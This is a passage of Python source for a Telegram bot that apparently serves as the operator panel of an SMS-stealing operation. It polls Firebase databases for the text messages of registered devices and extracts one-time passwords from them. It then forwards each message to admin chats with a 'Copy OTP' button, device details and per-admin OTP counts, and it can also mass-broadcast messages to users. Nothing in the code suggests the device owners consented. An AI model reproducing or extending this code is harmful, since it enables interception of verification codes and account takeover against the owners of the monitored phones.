            rows.append([InlineKeyboardButton(f"Messages: {lbl}", callback_data=f"msgs:{d.id}")])
            
        rows.append([InlineKeyboardButton("Back to Home", callback_data="home")])
        await wait_msg.edit_text(f"Search Results for: {', '.join(search_terms)}\nDirectly open inbox:", reply_markup=InlineKeyboardMarkup(rows))
        return

    if action == "broadcast_msg":
        pending_action.pop(chat_id)
        targets = chats_registry.get(bot_token, set())
        wait_msg = await update.message.reply_text(f"Broadcasting to {len(targets)} users...")
        
        async def send_bc(cid):
            if cid == chat_id: return False
            try:
                await _main_app.bot.send_message(cid, text)
                return True
            except:
                return False

        tasks = [send_bc(cid) for cid in targets]
        results = await asyncio.gather(*tasks, return_exceptions=True)
        
        sent = sum(1 for r in results if r is True)
        failed = len(targets) - sent - (1 if chat_id in targets else 0)
            
        await wait_msg.edit_text(f"BROADCAST COMPLETE\n━━━━━━━━━━━━━━━━━━\nSent    : {sent}\nFailed  : {failed}", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Admin Panel", callback_data="admin_refresh")]]))
        return

# ═══════════════════════════════════════════════════════
#  FIREBASE POLL — FAST CONCURRENT ENGINE
# ═══════════════════════════════════════════════════════

async def _forward_sms(device: Device, sms: dict) -> None:
    global total_otps_processed
    body = sms.get("body") or sms.get("message") or sms.get("text") or ""
    if not body: return

    total_otps_processed += 1
    label = device_label(device)
    otp   = extract_otp(body)
    msg_text = auto_forward_msg(sms, label)
    
    master_log_sms(", ".join(device.numbers) if device.numbers else device.id[:8], body, otp)
    
    kb_rows = []
    if otp: kb_rows.append([InlineKeyboardButton(f"Copy OTP: {otp}", callback_data=f"cp:{otp}")])
    kb_rows.append([
        InlineKeyboardButton("View All Messages", callback_data=f"msgs:{device.id}"),
        InlineKeyboardButton("Device Info",  callback_data=f"info:{device.id}"),
    ])
    markup = InlineKeyboardMarkup(kb_rows)

    send_tasks = []

    if _main_app:
        for adm in ADMIN_IDS:
            if adm in all_users and all_users[adm].get("global_spam"):
                if otp: 
                    all_users.setdefault(adm, {})["otp_count"] = all_users.get(adm, {}).get("otp_count", 0) + 1
                    save_user(adm)
                send_tasks.append(_main_app.bot.send_message(adm, msg_text, reply_markup=markup))

    for bot_token, chat_dict in list(user_focus.items()):
        app_to_use = _main_app
        users_db = all_users
        if not app_to_use: continue

        focused_chats = [cid for cid, did in chat_dict.items() if did == device.id and cid in ADMIN_IDS]
        target_chats = set(focused_chats)
        
        for chat_id in target_chats:
            if otp: 
                users_db.setdefault(chat_id, {})["otp_count"] = users_db.get(chat_id, {}).get("otp_count", 0) + 1
                save_user(chat_id)
            send_tasks.append(app_to_use.bot.send_message(chat_id, msg_text, reply_markup=markup))
            
    if send_tasks:
        await asyncio.gather(*send_tasks, return_exceptions=True)

async def poll_single_db(tag: str, url: str) -> int:
    try:
        r_main, r_user, r_root = await asyncio.gather(
            fb_get("All_Users/sms", url), fb_get("user_sms", url), fb_get("sms", url)
        )
        
        forwarded = 0
        devices_in_db = GLOBAL_DEVICE_CACHE.get(tag, [])
        device_map = {d.id: d for d in devices_in_db}
        
        for bulk_data in (r_main, r_user, r_root):
            if not isinstance(bulk_data, dict): continue
            for dev_id, sms_dict in bulk_data.items():
                if not isinstance(sms_dict, dict): continue
                device = device_map.get(dev_id)
                for k, sms in sms_dict.items():
                    if not isinstance(sms, dict): continue
                    sk = seen_key(dev_id, k)
                    if sk in seen_ids: continue
                    seen_ids.add(sk)
                    if device:
                        try:
                            await _forward_sms(device, sms)
                            forwarded += 1
                        except: pass
                            
        type4_devs = [d for d in devices_in_db if d.sms_path.endswith("receivedSms")]
        if type4_devs:
            async def fetch_t4_sms(d: Device):
                fwd = 0
                sms_dict = await fb_get(d.sms_path, d.base_url)
                if isinstance(sms_dict, dict):
                    for k, sms in sms_dict.items():
                        if not isinstance(sms, dict): continue
                        sk = seen_key(d.id, k)
                        if sk in seen_ids: continue
                        seen_ids.add(sk)
                        try:
                            await _forward_sms(d, sms)
                            fwd += 1
                        except: pass
                return fwd
            results = await asyncio.gather(*(fetch_t4_sms(d) for d in type4_devs))
            forwarded += sum(results)
            
        return forwarded
    except: return 0

async def _update_global_cache():
    dbs_to_poll = dict(DATABASES)
    for i, g_url in enumerate(SETTINGS.get("global_panels", [])):
        dbs_to_poll[f"G_{i}"] = g_url
            
    for uid, uinfo in all_users.items():
        if uid in ADMIN_IDS:
            for i, db_url in enumerate(get_user_dbs(uinfo)):
                dbs_to_poll[f"U_{uid}_{i}"] = db_url

    all_devices_gathered = []
    for tag, url in dbs_to_poll.items():
        try:
            devs = await fetch_db_data(tag, url)
            GLOBAL_DEVICE_CACHE[tag] = devs
            all_devices_gathered.extend(devs)
        except: pass
        
    unique_devices = []
    seen_ids = set()
    seen_numbers = set()

    for d in all_devices_gathered:
        if d.id in seen_ids:
            continue
        seen_ids.add(d.id)
        if d.numbers:
            new_nums = [num for num in d.numbers if num not in seen_numbers]
            if not new_nums:
                continue 
            d.numbers = new_nums
            seen_numbers.update(new_nums)
        
        unique_devices.append(d)

    dev_list = unique_devices
    dev_list.sort(key=lambda d: (0 if d.status == "online" else 1, 0 if len(d.numbers) > 0 else 1, -d.timestamp))
    GLOBAL_DEVICE_CACHE["ALL"] = dev_list

async def poll_loop(app: Application) -> None:
    global first_run, _main_app
    _main_app = app
    while True:
        try:
            await _update_global_cache()
            dbs_to_poll = dict(DATABASES)
            for i, g_url in enumerate(SETTINGS.get("global_panels", [])):
                dbs_to_poll[f"G_{i}"] = g_url
                    
            for uid, uinfo in all_users.items():
                if uid in ADMIN_IDS:
                    for i, db_url in enumerate(get_user_dbs(uinfo)):
                        dbs_to_poll[f"U_{uid}_{i}"] = db_url
            
            if first_run:
                for tag, url in dbs_to_poll.items():
                    r_main, r_user, r_root = await asyncio.gather(
                        fb_get("All_Users/sms", url), fb_get("user_sms", url), fb_get("sms", url)
                    )
                    for bulk in (r_main, r_user, r_root):
                        if not isinstance(bulk, dict): continue
                        for dev_id, sms_dict in bulk.items():
                            if not isinstance(sms_dict, dict): continue
                            for k in sms_dict: seen_ids.add(seen_key(dev_id, k))
                                
                    type4_devs = [d for d in GLOBAL_DEVICE_CACHE.get(tag, []) if d.sms_path.endswith("receivedSms")]
                    if type4_devs:
                        async def init_t4(d: Device):
                            sms_dict = await fb_get(d.sms_path, d.base_url)
                            if isinstance(sms_dict, dict):
                                for k in sms_dict: seen_ids.add(seen_key(d.id, k))
                        await asyncio.gather(*(init_t4(d) for d in type4_devs))
                        
                first_run = False
                tlog("Private Bot Engine ready! Monitoring DBs...")
            else:
                tasks = [poll_single_db(tag, url) for tag, url in dbs_to_poll.items()]
                await asyncio.gather(*tasks)
        except Exception: pass
        await asyncio.sleep(POLL_INTERVAL)

# ═══════════════════════════════════════════════════════
#  MAIN ENTRY POINT
# ═══════════════════════════════════════════════════════

def main() -> None:
    if not TOKEN: raise SystemExit("TOKEN is missing!")

    app = (
        Application.builder()
        .token(TOKEN)
        .connection_pool_size(1000)
        .pool_timeout(60.0)
        .connect_timeout(30.0)
        .read_timeout(30.0)
        .write_timeout(30.0)
        .build()
    )

    app.add_handler(CommandHandler("start",   cmd_start))
    app.add_handler(CallbackQueryHandler(on_callback))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
    app.add_error_handler(global_error_handler)

    async def post_init(application: Application) -> None:
        load_data()
        asyncio.create_task(poll_loop(application))
        asyncio.create_task(auto_save_loop())

    app.post_init = post_init
    app.run_polling(drop_pending_updates=True)

if __name__ == "__main__":
    main()